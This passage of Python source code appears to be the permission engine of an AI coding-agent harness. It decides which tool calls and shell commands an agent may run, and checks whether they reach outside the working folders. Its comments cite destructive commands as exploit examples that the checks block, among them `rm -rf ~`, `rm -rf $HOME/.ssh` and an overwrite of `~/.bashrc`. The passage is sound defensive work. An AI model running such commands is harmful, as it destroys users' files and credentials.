                    self._match_any(self.allow_rules, "Read", ti, None, action="allow") is not None:
                return True
        return False

    @staticmethod
    def _ro_read_text(text: str) -> str:
        """3.6.0.48 (review bash-reads#2): `text` without what names no file it reads: the bodies of its
        here-documents (the text the command reads on its input; the commands of an unquoted body's `$( )` are
        fragments of their own), a here-string's word, and the target of an output redirection (`> f`, `2>>f`,
        `>&2`). Quoted text is kept as it is; an input redirection (`< f`) stays."""
        out, pending, i, n, q = [], [], 0, len(text), ""
        while i < n:
            c = text[i]
            if c == "\n" and not q and pending:
                out.append(c)
                i += 1
                for delim, tabs in pending:
                    i = _scan.heredoc_body_end(text, i, delim, tabs)
                pending = []
                continue
            if q == "'":
                q = "" if c == "'" else q
            elif c == "\\":
                out.append(text[i:i + 2])
                i += 2
                continue
            elif q == '"':
                q = "" if c == '"' else q
            elif c in "'\"":
                q = c
            elif text.startswith("<<", i) and not text.startswith("<<<", i):
                opener = _scan.heredoc_opener(text, i)
                if opener is not None:
                    pending.append(opener[1:])
                    out.append(" ")
                    i = opener[0]
                    continue
            elif (text.startswith("<<<", i) or c == ">") and not text.startswith(">(", i):
                k = len(out)
                while k and out[k - 1].isdigit():
                    k -= 1
                if k < len(out) and (k == 0 or out[k - 1] in " \t\n;|&("):
                    del out[k:]  # the `2` of `2>f`
                j = i + (3 if c == "<" else 1)
                while j < n and text[j] in ">|&":
                    j += 1
                while j < n and text[j] in " \t":
                    j += 1
                wq = ""
                while j < n:
                    ch = text[j]
                    if wq:
                        wq = "" if ch == wq else wq
                        j += 2 if (ch == "\\" and wq == '"') else 1
                        continue
                    if ch.isspace() or ch in ";&|<>()":
                        break
                    wq = ch if ch in "'\"" else ""
                    j += 2 if ch == "\\" else 1
                out.append(" ")
                i = j
                continue
            out.append(c)
            i += 1
        return "".join(out)

    def _bash_outside_reads(self, command: str, rules=()) -> "Optional[list]":
        """3.6.0.48 Q12: the paths outside the working folders (`_read_inside`) that the commands of `command` the
        read-only list passes read -- [] when there are none; None when one of them names a word Halo cannot place
        (a `$VAR` other than `~`/`$HOME`/`$PWD`, an unknown `~user`, a relative word after a `cd` Halo cannot follow,
        one of Git Bash's own folders, a glob that climbs with `..`) and no bare Read allow rule covers it. A command
        one of the person's own Bash allow `rules` names is left to that rule. A program that opens files by itself
        (`python -c`, a script) is not read for paths, and neither is a command that is not on the read-only list
        (its ask is the mode's own; crew/run_consent lifts that ask and this one alike)."""
        out: list = []
        unplaced = False
        git_runs = None
        for frag, cwd in self._ro_fragments(command, self._bash_start()):
            normalized = strip_wrappers_and_env(frag)
            text = frag if is_read_only_bash_segment(frag) else normalized
            if not is_read_only_bash_segment(text):
                continue
            if any(r.kind in ("exact", "prefix", "glob") and _pattern_matches_text(r.kind, r.value, normalized)
                   for r in rules):
                continue
            if _is_git_segment(frag):
                git_runs = self._git_runs_repo_program(command) if git_runs is None else git_runs
                if git_runs:  # it needs a rule of the person's anyway (perms:P5)
                    continue
            try:
                tokens = shlex.split(self._ro_read_text(text), posix=True)  # 3.6.0.48 (review bash-reads#2)
            except ValueError:
                unplaced = True
                continue
            if tokens and self._xargs_feeds(frag, tokens[0]) and not self._xargs_input_placed(command, frag, cwd):
                unplaced = True  # 3.6.0.48 (FIX2-A): `... | xargs cat` reads words from its input: not placed
                continue
            path_words = self._ro_path_words(tokens) if tokens else []
            for raw in path_words:
                raw = _ps.expand_pwd_token(_ps.expand_home_token(raw), cwd)
                for tok in _words.brace_expand(raw):
                    tok = _ps.expand_home_token(tok)
                    if "$" in tok or "`" in tok or tok.startswith("~"):
                        unplaced = True
                        continue
                    for reading in self._bash_drive_readings(tok, cwd):
                        if reading.replace("\\", "/") in self._RO_DEVICE_NAMES:  # 3.6.0.48 (review bash-reads#4)
                            continue
                        rooted = Path(reading).is_absolute() or reading.startswith(("/", "\\"))
                        network = os.name == "nt" and reading.replace("\\", "/").startswith("//")  # never opened here
                        if (not rooted and cwd is None) or (rooted and _ps.bash_mount_path(reading)) or network:
                            unplaced = True
                            continue
                        full = reading if rooted else str(cwd / reading)
                        fulls = [full]
                        if any(ch in reading for ch in "*?[") or _ps.glob_unread_by_python(reading):
                            folder = _ps.glob_literal_folder(full)
                            if ".." in full.replace("\\", "/")[len(folder):].split("/"):
                                unplaced = True
                                continue
                            # 3.6.0.48 (review bash-reads#3, #5): what the glob matches (a link inside that leads out
                            # is rated where it leads), the word itself when a file has that very name (bash reads a
                            # word that matches nothing, or a quoted one, as it is), its literal folder when that
                            # reading may miss a file
                            found, unsure = self._bash_glob(full)
                            literal = os.path.lexists(full)
                            fulls = found + ([full] if literal else []) + \
                                ([folder or "/"] if unsure is not None and (found or not literal) else [])
                        for one in fulls:
                            target = Path(one)
                            if not self._read_inside(target) and target not in out:
                                out.append(target)
        if unplaced and not any(r.tool == "Read" and r.kind == "bare" for r in self.allow_rules):
            return None
        return out

    def _xargs_feeds(self, frag: str, verb: str) -> bool:
        """3.6.0.48 (FIX2-A, Q12): True when `xargs` runs `verb`, a verb that reads the files its words name, in
        `frag` (`xargs cat`, `xargs -0 grep x`): the words come from its input, which Halo does not read."""
        head = _EXE_EXT_RE.sub("", verb.lower()) if os.name == "nt" else verb.lower()
        if head not in self._RO_PATH_VERBS:
            return False
        for t in _tokenize_loose(frag):
            if t == verb:
                return False
            if t.replace("\\", "/").rsplit("/", 1)[-1] in ("xargs", "xargs.exe"):
                return True
        return False

    _XARGS_FIND_PRINTS = frozenset({"-printf", "-fprintf", "-ls", "-fls", "-fprint", "-fprint0", "-exec", "-execdir",
                                    "-ok", "-okdir"})

    _XARGS_GREP_SHORT = frozenset("lLrRiIwxEFGPsHhnoZzav")  # grep's value-less short options (no -c, -e, -f, -m ...)
    _XARGS_GREP_LONG = frozenset({
        "--files-with-matches", "--files-without-match", "--recursive", "--dereference-recursive", "--ignore-case",
        "--no-messages", "--word-regexp", "--line-regexp", "--extended-regexp", "--fixed-strings", "--perl-regexp",
        "--basic-regexp", "--null", "--text", "--invert-match"})

    def _grep_lists_files(self, tokens: list) -> bool:
        """3.6.0.48 (Q12): True when this grep prints only the names of files it read (`-l`, `-L`) and every option
        of it is a value-less one from the lists above (or `--include=`, `--exclude=`, `--exclude-dir=`), so that
        no option's value can stand for the listing option (`grep -e -l x` prints lines, not names)."""
        lists = False
        for t in tokens[1:]:
            if t == "--":
                break
            if not t.startswith("-") or t == "-":
                continue
            if t.startswith("--"):
                if t not in self._XARGS_GREP_LONG and not t.startswith(("--include=", "--exclude=", "--exclude-dir=")):
                    return False
                lists = lists or t in ("--files-with-matches", "--files-without-match")
            elif not set(t[1:]) <= self._XARGS_GREP_SHORT:
                return False
            else:
                lists = lists or "l" in t[1:] or "L" in t[1:]
        return lists

    def _xargs_input_placed(self, command: str, frag: str, cwd) -> bool:
        """3.6.0.48 (FIX2-A, Q12): True when every `xargs` fragment `frag` of `command` reads the output of the stage
        before it in a pipeline that prints only paths below folders in the working folders: `find <inside>` (no
        -printf, -ls, -exec), `git ls-files` (no --format), `ls <inside>`, or a grep that lists the files it read
        (`grep -rl x <inside>`: `_grep_lists_files`). Anything else: False."""
        command = _join_bash_continuations(command)  # 3.6.0.48 review (bash-reads#0): as the walk reads `frag`
        if cwd is None:
            return False
        seps: list = []
        segs = _split_bash(command, opener_scan=True, seps=seps)[0]
        where = [i for i, seg in enumerate(segs) if seg == frag]
        if not where:
            return False
        for k in where:
            if k == 0 or seps[k - 1] != "|":
                return False
            try:
                tokens = shlex.split(strip_wrappers_and_env(segs[k - 1]), posix=True)
            except ValueError:
                return False
            head = _EXE_EXT_RE.sub("", tokens[0].lower()) if tokens else ""
            if head == "find":  # 3.6.0.48 (review bash-reads#3): one that follows links prints names they lead to
                if any(t in self._XARGS_FIND_PRINTS or t == "-follow" or re.fullmatch(r"-[HP]*L[HLP]*", t)
                       for t in tokens):
                    return False
            elif head == "git":
                if tokens[1:2] != ["ls-files"] or any(t.startswith("--format") for t in tokens):
                    return False
            elif head in ("grep", "egrep", "fgrep"):
                if not self._grep_lists_files(tokens) or any(
                        t == "--dereference-recursive" or re.fullmatch(r"-[^-]*R.*", t) for t in tokens):
                    return False
            elif head != "ls":
                return False
            for w in self._ro_path_words(tokens):
                if any(ch in w for ch in "$`~") or ".." in w.replace("\\", "/").split("/"):
                    return False
                target = Path(w) if (Path(w).is_absolute() or w.startswith(("/", "\\"))) else Path(cwd) / w
                if (os.name == "nt" and w.startswith(("/", "\\"))) or not self._read_inside(target):
                    return False
        return True

    def _bash_reads_outside(self, command: str, rules=()) -> bool:
        """3.6.0.48 Q12: True when a command of `command` the read-only list passes reads, or may read, outside the
        working folders (`_bash_outside_reads`)."""
        found = self._bash_outside_reads(command, rules)
        return found is None or bool(found)

    def _bash_is_edit_like_in_workdir(self, command: str) -> bool:
        # finding 7 / review item 2: judge every segment against the cwd IN
        # EFFECT AT THAT POINT (a leading `cd ~`, a bare `cd`, `cd -- ~` or
        # `cd -P ~` re-bases every later relative path -- `cd; rm -rf .ssh`
        # deletes ~/.ssh). An unknown cwd (cd $VAR, cd -, popd) fails the
        # whole check -- outside, never silently the project cwd.
        pairs, final = self._bash_cwd_walk(command, self._bash_start())
        if not pairs or final is None:
            return False
        for seg, cur in pairs:
            try:
                tokens = shlex.split(seg, posix=True)
            except ValueError:
                return False
            if not tokens:
                return False
            if tokens[0] in ("cd", "pushd", "popd"):
                continue
            if tokens[0] not in _EDIT_LIKE_BASH_CMDS or cur is None:
                return False
            live_cwd = cur
            for tok in tokens[1:]:
                if tok.startswith("-"):
                    # finding 6: a `--opt=value` whose value carries a path
                    # separator or `~` can retarget the write
                    # (`cp a --target-directory=/etc`) -- not inert.
                    if "=" in tok:
                        _opt, _val = tok.split("=", 1)
                        if "/" in _val or "\\" in _val or _val.startswith("~"):
                            return False
                    continue
                # finding 12: `~`, `$HOME`, `$(...)`, backticks -- NEVER
                # resolved as an ordinary cwd-relative path string; a shell
                # would expand these to something outside acceptEdits'
                # control, so treat the whole command as OUTSIDE the
                # working dirs rather than silently auto-allowing it
                # (verified exploit: `rm -rf ~`, `rm -rf $HOME/.ssh`).
                if tok.startswith("~") or tok.startswith("$") or "$(" in tok or "`" in tok:
                    return False
                # finding 6: redirects (`>~/.bashrc`, `>>x`, `<y`) and
                # glob/brace characters (`rm -rf {..,x}` expands past the
                # workdir) -- a shell expands all of these; none of them is
                # a literal path this check can vouch for.
                if any(ch in tok for ch in "<>{}*?"):
                    return False
                candidate = Path(tok)
                target = candidate if candidate.is_absolute() else (live_cwd / candidate)
                if not self._in_working_dirs(target) or (self.mode == "acceptEdits" and _in_git_folder(target)):  # P5
                    return False
        return True

    @staticmethod
    def _whole_tool_rule(rules: list, tool: str) -> Optional[Rule]:
        """3.6.0.49: the first rule for `tool` as a whole: its bare name (`Read`) or a tool-name pattern (`Re*`)."""
        return next((r for r in rules if (r.kind == "bare" and r.tool == tool)
                     or (r.kind == "tool_glob" and fnmatch.fnmatchcase(tool, r.tool))), None)

    def _unplaced_read(self) -> Decision:
        """3.6.0.46 LF-1 (r2): a read of a file Halo cannot place (a `file:` address it cannot read as one local path)
        meets every Read deny and ask path rule; without one it is decided as a read outside the working folders.
        3.6.0.49: it meets a rule for the whole Read tool too (`Read` alone, or a tool-name pattern such as `Re*`),
        as a read Halo can place does; such a rule was passed over here, so the address got the mode's answer."""
        deny = self._first_path_rule(self.deny_rules, "Read")
        if deny is None:
            deny = self._whole_tool_rule(self.deny_rules, "Read")
        if deny is not None:
            return Decision("deny", f"denied by rule {deny.raw!r}", source=deny.source, matched_rule=deny)
        ask = None
        if self.mode != "bypassPermissions":
            ask = self._first_path_rule(self.ask_rules, "Read")
            if ask is None:
                ask = self._whole_tool_rule(self.ask_rules, "Read")
        if ask is not None:
            return self._resolve_ask("Read", {}, None, ask)
        if self.mode in ("auto", "bypassPermissions"):
            return Decision("allow", "mode allows (no deny/ask rule matched)", source="mode")
        return self._mode_table_decision("Read", {}, None, category="read_outside")

    def browser_file_read(self, address: str) -> Optional[Decision]:
        """3.6.0.46 LF-1: the Read decision of a `file:` address's path (None for any other address); a read Halo
        cannot place meets every Read path rule. 3.6.0.48 (L966): the Browser tool also asks it for the live page and
        its frames before it answers a page's text or picture."""
        kind, local = browser_address_kind(address)
        if kind != "file":
            return None
        if local is None:  # r2: a read Halo cannot place
            return self._unplaced_read()
        as_read = self._decide("Read", {"file_path": local}, None)
        from halo_harness.tools.halo_secrets import worker_refusal
        why = worker_refusal("Read", self._resolve_target_path(local))
        return Decision("deny", why, source="worker") if why else as_read

    def _link_note(self, tool_name: str, tool_input: dict, tool) -> str:
        """3.6.0.48 (E-M3): a read outside is rated by the real place of its path (links and junctions followed), so
        when that differs from the path as written the ask card says where it leads; '' when it does not."""
        try:
            if tool_name == "Read":
                path_str = tool.permission_content(tool_input) if tool is not None else _str_field(tool_input, "file_path")
                target = self._resolve_target_path(path_str)
            else:
                target = self._resolve_target_path(_str_field(tool_input, "path"))
                pattern = _str_field(tool_input, "pattern") if tool_name == "Glob" else ""
                if pattern:
                    from halo_harness.tools.glob_tool import pattern_root
                    target = pattern_root(target or self.cwd, pattern)
            if target is None:
                return ""
            written = os.path.normpath(str(target))
            real = str(Path(written).resolve())
        except (OSError, RuntimeError, ValueError, TypeError):
            return ""
        return "" if os.path.normcase(real) == os.path.normcase(written) else f"; {written} leads to {real}"

    def _mode_table_decision(self, tool_name: str, tool_input: dict, tool, *,
                             category: Optional[str] = None) -> Decision:
        if tool_name == "Read" and self.tool_results_dir is not None:
            # H9 whole-tree review finding 21: see `tool_results_dir`'s own
            # docstring -- re-reading THIS session's own tool-result spill
            # file is never mode-gated, the same "no side effects requiring
            # permission" reasoning TodoWrite/ToolSearch get just below.
            # 2.0.0 fixpass item C: the legacy-state-dir-prefix rewrite
            # itself no longer happens here -- decide() does it for EVERY
            # Read call, in every mode, before any mode branching at all
            # (auto/bypassPermissions used to skip straight past this
            # method entirely, so a rewrite that only lived here never
            # fired for them). By the time tool_input reaches this point
            # it's already been rewritten if it needed to be.
            raw_path = tool_input.get("file_path") if isinstance(tool_input, dict) else None
            if isinstance(raw_path, str) and raw_path:
                try:
                    resolved = Path(_ps.windows_drive_path(raw_path)).resolve()
                    if resolved.is_relative_to(self.tool_results_dir.resolve()):
                        return Decision("allow", "Read is always allowed on this session's own tool-result "
                                         "spill files (no side effects requiring permission)", source="mode")
                except (OSError, ValueError):
                    pass
        if tool_name == "Builder":  # 3.6.0.0 R3: it asks through its own approval card (crew/session_tool.py)
            if self.mode == "dontAsk":
                return Decision("deny", "Builder asks the person on its own card, and dontAsk mode asks nothing", source="mode")
            return Decision("allow", "Builder asks the person on its own card before anything is written", source="mode")
        if tool_name == "AskUserQuestion":
            if self.mode == "dontAsk":
                return Decision("deny", "AskUserQuestion errors on a tool call in dontAsk mode", source="mode")
            return Decision("allow", "AskUserQuestion is allowed in every mode except dontAsk", source="mode")
        if tool_name in UNGATED_TOOL_NAMES:  # 3.1.8.0 R4; 3.6.0.0 R16: one named set
            # finding 12: permission-free tools -- no side effects a mode
            # table needs to gate, in EVERY mode (an explicit deny/ask rule,
            # already checked before this fallback is ever reached, still
            # overrides this).
            return Decision("allow", f"{tool_name} is always allowed (no side effects requiring permission)", source="mode")
        if tool_name in DELEGATE_TOOL_NAMES:  # 3.6.0.0 R16: Workflow too (it spawns through the Agent path)
            # H6 scope B: spawning a sub-agent is never mode-table-gated --
            # depth-1 and the <=4-concurrent cap (agent/subagent.py) are the
            # real guardrails, matching "no cyber blocks" (an explicit
            # deny/ask rule for Agent/Task, already checked before this
            # fallback is ever reached, still overrides this).
            return Decision("allow", f"{tool_name} hands work to sub-agents and is always allowed "
                                     "(each sub-agent's own permissions and the depth/concurrency limits gate it)",
                             source="mode")
        if tool_name == "EnterPlanMode" and self.print_mode:
            # H6 scope C / brief: "EnterPlanMode ... allowed in -p" -- only
            # ever NARROWS capability (every mode's Write/Edit gets
            # stricter, never looser, once "plan" is active), so `-p`
            # never needs an interactive prompt to skip the way an
            # ordinary "ask" category would (an explicit deny/ask rule,
            # already checked before this fallback is reached, still
            # overrides this). Interactive sessions fall through to the
            # ordinary category/mode-table lookup below so a real
            # permission_request is still shown when the mode calls for one.
            return Decision("allow", "EnterPlanMode is allowed outright in print mode (only narrows capability)",
                             source="mode")
        category = category or self._categorize(tool_name, tool_input, tool)
        action = _MODE_TABLE.get(category, _MODE_TABLE["other"]).get(self.mode, "ask")
        if action == "deny" and self.mode == "plan":
            return Decision("deny", plan_mode_refusal("this Bash command" if tool_name == "Bash" else tool_name),
                            source="mode")
        if action == "ask":
            # review finding 3: computed for every interactive ask too,
            # same reasoning as `_resolve_ask` above.
            suggestion = self.suggest_rule(tool_name, tool_input)
            if self.print_mode:
                reason = f"mode {self.mode!r} would ask for this {tool_name} call ({category})"
                denial = {"tool_name": tool_name, "tool_input": tool_input, "reason": reason, "suggested_rule": suggestion}
                return Decision("deny", reason + " -- no interactive prompt in print mode", source="mode",
                                 suggested_rule=suggestion, permission_denial=denial, mode_ask=True, category=category)
            reason = f"mode {self.mode!r} {action}s {category} calls (no explicit rule matched)"
            if category == "read_outside" and tool_name in ("Read", "Glob", "Grep"):
                reason += self._link_note(tool_name, tool_input, tool)  # 3.6.0.48 (E-M3)
            return Decision(action, reason, source="mode", suggested_rule=suggestion, mode_ask=True, category=category)
        reason = f"mode {self.mode!r} {action}s {category} calls (no explicit rule matched)"
        return Decision(action, reason, source="mode")

    # ---- entry point ------------------------------------------------------

    def decide(self, tool_name: str, tool_input: Optional[dict] = None, tool=None) -> Decision:
        """finding 15: any path-resolution error (e.g. a NUL byte in a
        path -- `Path.resolve()` raises `ValueError` at the OS level) is
        caught here, ONCE, at the single entry point every caller uses --
        never left to kill the whole turn.

        H3 fix (a): `_decide`'s own deny-rule branches (a straight DENY
        rule hit, `--disallowedTools`, Bash/PowerShell deny, the NUL-byte
        path-error branch just below) never populated `Decision.
        permission_denial` themselves -- only the ask-turned-into-deny
        branches (`_resolve_ask`, `_mode_table_decision`'s print-mode ask
        path) did, so a plain deny-rule hit never showed up in the `-p`
        JSON result's `permission_denials` array even though Claude Code's
        own does. Rather than touching every `Decision("deny", ...)` call
        site individually, EVERY deny outcome is backfilled here, once, at
        the single entry point -- matching Claude Code.

        2.0.0 fixpass item C: the legacy-state-dir-prefix rewrite for a
        Read call ALSO happens here, first, for the same "single entry
        point every caller/every mode uses" reason -- it used to live only
        in `_mode_table_decision`, which `auto`/`bypassPermissions` never
        reach (they short-circuit to an allow straight out of `_decide`),
        so a dead old-state-dir pointer in `tool_input` was never fixed up
        for those two modes even though the call was allowed; the Read
        tool that then actually ran still reached for a path that no
        longer exists. Mutates `ti` (the same dict object the caller
        passed, when one was passed) IN PLACE, same as before."""
        ti = tool_input if tool_input is not None else {}
        try:
            # Still inside the finding-15 try/except below on purpose: a
            # path-resolution error here is exactly the same class of
            # failure _decide()'s own NUL-byte case guards against, and
            # must be denied, not left to kill the whole turn, the same way.
            # 3.6.0.51: on Windows a Git Bash drive path (`/c/x/f.py`) is read as Git Bash reads it, in place, so
            # the rules judge the real file and the tool then gets the spelling they judged. (The armed packs are
            # asked before this, and read it the same way first: agent/policy_gate._asked.)
            git_bash_paths(tool_name, ti)
            if tool_name == "Read" and isinstance(ti, dict):
                raw_path = ti.get("file_path")
                if isinstance(raw_path, str) and raw_path:
                    from halo_harness.config.paths import rewrite_legacy_state_dir_prefix
                    rewritten = rewrite_legacy_state_dir_prefix(raw_path)
                    if rewritten != raw_path:
                        ti["file_path"] = rewritten
            decision = self._decide(tool_name, ti, tool)
            if decision.action != "deny" and tool_name in ("Read", "Grep"):  # 3.6.0.32 C2: a worker, Halo's secrets
                from halo_harness.tools.halo_secrets import worker_refusal
                raw = _str_field(ti, "file_path" if tool_name == "Read" else "path")
                why = worker_refusal(tool_name, self._resolve_target_path(raw) if raw else
                                     (self.cwd if tool_name == "Grep" else None))
                if why:
                    decision = Decision("deny", why, source="worker")
            if decision.action != "deny" and tool_name == "Browser" and \
                    _str_field(ti, "action") in ("open", "read", "screenshot"):
                as_read = self.browser_file_read(browser_address(ti, tool))
                if as_read is not None:  # 3.6.0.46 LF-1: a file: address is a Read of its path too; the stricter wins
                    if as_read.action == "deny" or (as_read.action == "ask" and decision.action == "allow"):
                        as_read.permission_denial = None
                        decision = as_read
        except (ValueError, OSError) as e:
            decision = Decision("deny", f"could not resolve a path for this {tool_name} call: {e}", source="error")
        except (TypeError, AttributeError) as e:
            # review item 21: a malformed tool_input (a field of the wrong
            # type) is an error result for this one call, never a dead turn.
            decision = Decision("deny", f"could not read the arguments of this {tool_name} call: {e}", source="error")
        for guard in self.guards if decision.action in ("allow", "ask") else ():
            try:
                replaced = guard.check(tool_name, ti, decision, self)
            except (ValueError, OSError, TypeError, AttributeError, KeyError):
                replaced = None
            if replaced is not None:
                decision = replaced
                if decision.action == "deny":
                    break
        if decision.action == "deny" and decision.permission_denial is None and self.print_mode:
            decision.permission_denial = {
                "tool_name": tool_name, "tool_input": ti,
                "reason": decision.reason, "suggested_rule": decision.suggested_rule,
            }
        return decision

    # vibes/review.md finding 9: tools whose plan-mode ban must run BEFORE
    # allow rules (the mode table's plan-column deny was consulted too
    # late -- an allow rule for Edit let writes through in plan mode).
    # Deliberately excludes the no-side-effect tools the mode table itself
    # always allows (the delegate tools, TodoWrite/ToolSearch, the task
    # board, SendUserMessage, AskUserQuestion/EnterPlanMode) and
    # Read/Glob/Grep (plan mode allows reads).
    _PLAN_BAN_EXEMPT = DELEGATE_TOOL_NAMES | frozenset({
        "TodoWrite", "ToolSearch", "AskUserQuestion", "EnterPlanMode",
        "Read", "Glob", "Grep", "ExitPlanMode", "TaskCreate", "TaskUpdate", "SendUserMessage",
    })

    def _decide(self, tool_name: str, tool_input: dict, tool) -> Decision:
        # vibes/review.md finding 8: `Task` is Claude Code's historical
        # alias for the SAME tool -- canonicalized up front so every rule
        # (deny/ask/allow, bare/agent-kind, catalog removal) written
        # against `Agent` also governs `Task` (the alias used to escape
        # them all).
        if tool_name == "Task":
            tool_name = "Agent"
        if tool_name == "Bash":
            return self._decide_bash(tool_input)
        if tool_name == "PowerShell":
            return self._decide_powershell(tool_input)

        hit = self._path_rule_hit(self.deny_rules, tool_name, tool_input, tool, action="deny")
        if hit is None:
            hit = self._match_any(self.deny_rules, tool_name, tool_input, tool, action="deny")
        if hit is not None:
            return Decision("deny", f"denied by rule {hit.raw!r}", source=hit.source, matched_rule=hit)
        if tool_name == "Workflow" and (hit := _agent_rule(self.deny_rules)) is not None:
            return Decision("deny", f"denied by rule {hit.raw!r} (a workflow spawns sub-agents)", source=hit.source,
                            matched_rule=hit)

        if self.mode != "bypassPermissions":
            hit = self._path_rule_hit(self.ask_rules, tool_name, tool_input, tool, action="ask")
            if hit is None:
                hit = self._match_any(self.ask_rules, tool_name, tool_input, tool, action="ask")
            if hit is None:  # 3.3.13.1 (PERMS-2): a network path no rule can be matched to is asked
                hit = self._dir_read_ask_hit(tool_name, tool_input) or unc_ask(self, tool_name, tool_input, tool)
            if hit is None and tool_name == "Workflow":  # 3.6.0.0 R16: an ask written for Agent asks for a workflow
                hit = _agent_rule(self.ask_rules)
            if hit is not None:
                return self._resolve_ask(tool_name, tool_input, tool, hit)

        # finding 9: the plan-mode write ban, BEFORE allow rules -- an
        # allow rule must never lift what plan mode exists to enforce.
        # (MCP tools are included unless their server marks them
        # readOnlyHint -- 3.2.2.0 R4's `read_tool`; the web reads and the
        # other read tools categorize as reads and pass straight through.)
        if self.mode == "plan" and tool_name not in self._PLAN_BAN_EXEMPT:
            category = self._categorize(tool_name, tool_input, tool)
            if category in ("edit_write_in_workdir", "other"):
                return Decision("deny", plan_mode_refusal(tool_name), source="mode")

        if self.mode in ("auto", "bypassPermissions"):
            return Decision("allow", "mode allows (no deny/ask rule matched)", source="mode")

        hit = self._path_rule_hit(self.allow_rules, tool_name, tool_input, tool, action="allow")
        if hit is None:
            hit = self._match_any(self.allow_rules, tool_name, tool_input, tool, action="allow")
        if hit is not None:
            return Decision("allow", f"allowed by rule {hit.raw!r}", source=hit.source, matched_rule=hit)

        return self._mode_table_decision(tool_name, tool_input, tool)

    # ---- suggested_rules ---------------------------------------------------

    def _suggest_abs_path_value(self, path) -> str:
        """`//`-prefixed absolute-path rule VALUE for `path` (finding 13):
        exactly two leading slashes total -- `_abs_posix` already returns
        its own leading `/` on POSIX (or a bare `C:/...` drive form on
        Windows), so the `//` marker must never DOUBLE it (the old bug:
        `//` + `/tmp/x` = `///tmp/x`, which `path_rule_regex` can't parse
        back to the right absolute location). Always forward-slashed, so
        this also never emits a backslash to double-escape on Windows."""
        posix = _abs_posix(path)
        if re.match(r"^[A-Za-z]:/", posix):
            return f"//{posix}"
        return f"//{posix.lstrip('/')}"

    def _suggest_path_value(self, target) -> str:
        """cwd-relative (bare, portable) when `target` is under this
        engine's cwd, else the `//`-absolute form above -- NEVER the raw,
        possibly-backslashed input string a model handed us verbatim
        (finding 13's `Read(/etc/hosts)`-resolves-as-cwd-relative bug and
        the doubled-backslash-on-Windows bug both come from that)."""
        try:
            rel = Path(target).resolve().relative_to(self.cwd.resolve())
            return str(rel).replace("\\", "/")
        except ValueError:
            return self._suggest_abs_path_value(target)

    def suggest_rule(self, tool_name: str, tool_input: Optional[dict] = None) -> Optional[str]:
        tool_input = tool_input or {}
        if tool_name == "Bash":
            command = _str_field(tool_input, "command").strip()
            if not command:
                return None
            # finding 13: one suggestion PER non-read-only segment -- a
            # multi-segment command like `cd /srv && make build` must not
            # suggest only a rule for `cd` (already read-only, needs no
            # rule at all) while leaving the segment that actually
            # triggered the ask/deny (`make build`) unaddressed.
            # 3.6.0.46 round four (B-card): and one per command inside `$( )`, backquotes, `<( )`, `( )`, `{ }` --
            # every command the allow rule wants a rule for (`_allow_covers`), so "always allow" covers the line.
            targets: list = []
            _allow_wants(command, not self._git_runs_repo_program(command), 0, targets)
            outside = self._bash_outside_reads(command) if not targets else None
            if outside:  # 3.6.0.48 Q12: a read outside: a Read rule for each folder it reads, as the Read tool's card
                folders = []
                for t in outside:
                    try:
                        value = self._suggest_abs_path_value(t if t.is_dir() else t.parent)
                    except (OSError, ValueError):
                        continue
                    rule = f"Read({_escape_rule_content(value + ('**' if value.endswith('/') else '/**'))})"
                    if rule not in folders:
                        folders.append(rule)
                if folders:
                    return ", ".join(folders)
            if not targets:
                targets = (split_bash_segments(command) or [command])[:1]
            suggestions: list = []
            for seg in targets:
                try:
                    tokens = shlex.split(seg, posix=True)
                except ValueError:
                    tokens = seg.split()
                if not tokens:
                    continue
                verb = tokens[0]
                # finding 9: a `*` in a command token is a literal star in
                # the suggested rule (`docker * --x` must not become
                # `Bash(docker *:*)`, a different, wider rule).
                if verb in _MULTI_WORD_VERBS and len(tokens) > 1:
                    text = f"Bash({_escape_rule_content(verb + ' ' + tokens[1]).replace('*', chr(92) + '*')}:*)"
                else:
                    text = f"Bash({_escape_rule_content(verb).replace('*', chr(92) + '*')}:*)"
                if text not in suggestions:
                    suggestions.append(text)
            return ", ".join(suggestions) if suggestions else None
        if tool_name == "PowerShell":
            raw = _str_field(tool_input, "command")
            command = raw.strip()
            head = lambda c: (canonicalize_powershell(c).split(None, 1) or [""])[0]  # noqa: E731
            rule = lambda w: f"PowerShell({_escape_rule_content(w)}:*)"  # noqa: E731
            if not head(command):
                return None
            # 3.6.0.46 round four (PS-allow): one rule per command powershell_allow_matches wants a rule for; when
            # those cannot cover the line (a method call, an assignment, a shape the reader cannot place), one exact
            # rule for the line, if the card's answer can carry it whole (it is cut at ", "); else as on 3.6.0.45
            got = _ps_allow.read(command)
            cmds, single = got if got is not None else ([command], True)
            named = [bool(head(c)) and (single or _ps_allow.nameable(head(c))) for c in cmds]
            heads = list(dict.fromkeys(head(c) for c, ok in zip(cmds, named) if ok))
            exact = f"PowerShell({_escape_rule_content(command).replace('*', chr(92) + '*')})"
            tries = ([rule(head(command))] if single else []) + \
                ([", ".join(rule(w) for w in heads)] if heads and all(named) else []) + \
                ([exact] if not any(x in exact for x in (", ", "\n", "\r")) else []) + [rule(head(command))]
            for text in tries:
                if powershell_allow_matches(raw, [parse_rule(t, action="allow") for t in text.split(", ")]):
                    return text
            return ", ".join(rule(w) for w in heads) or rule(head(command))
        if tool_name == "Read":
            path = _str_field(tool_input, "file_path")
            if not path:
                return None
            p = Path(path)
            target = p if p.is_absolute() else (self.cwd / p)
            return f"Read({_escape_rule_content(self._suggest_path_value(target))})"
        if tool_name in ("Edit", "Write"):
            path = _str_field(tool_input, "file_path")
            if not path:
                return None
            rel_dir = Path(path).parent
            return f"Edit({_escape_rule_content(self._suggest_path_value(rel_dir))}/**)"
        if tool_name in ("WebFetch", "Browser"):
            from urllib.parse import urlparse
            url = _str_field(tool_input, "url") if tool_name == "WebFetch" else browser_address(tool_input, None)
            host = urlparse(url).hostname
            return f"{tool_name}(domain:{host})" if host else None
        if tool_name.startswith("mcp__"):
            # finding 9: server names carry no `__`, so the FIRST `__` after
            # `mcp__` ends the server and the REST is the tool (which may
            # itself contain `__`) -- never cut the tool name at its own `__`.
            parts = tool_name.split("__", 2)
            if len(parts) >= 3:
                return f"mcp__{parts[1]}__{parts[2]}"
            if len(parts) == 2:
                return f"mcp__{parts[1]}"
            return None
        if tool_name == "Agent":
            t = tool_input.get("subagent_type") or tool_input.get("agent_type")
            return f"Agent({t})" if t else None
        if tool_name == "Skill":
            s = tool_input.get("skill")
            return f"Skill({s})" if s else None
        return tool_name


# =============================================================================
# 6. Loop/CLI integration helpers: assembling rule lists from Settings +
#    CLI flags, and freezing a session's tool catalog.
# =============================================================================

def split_tool_rule_list(text: str) -> list:
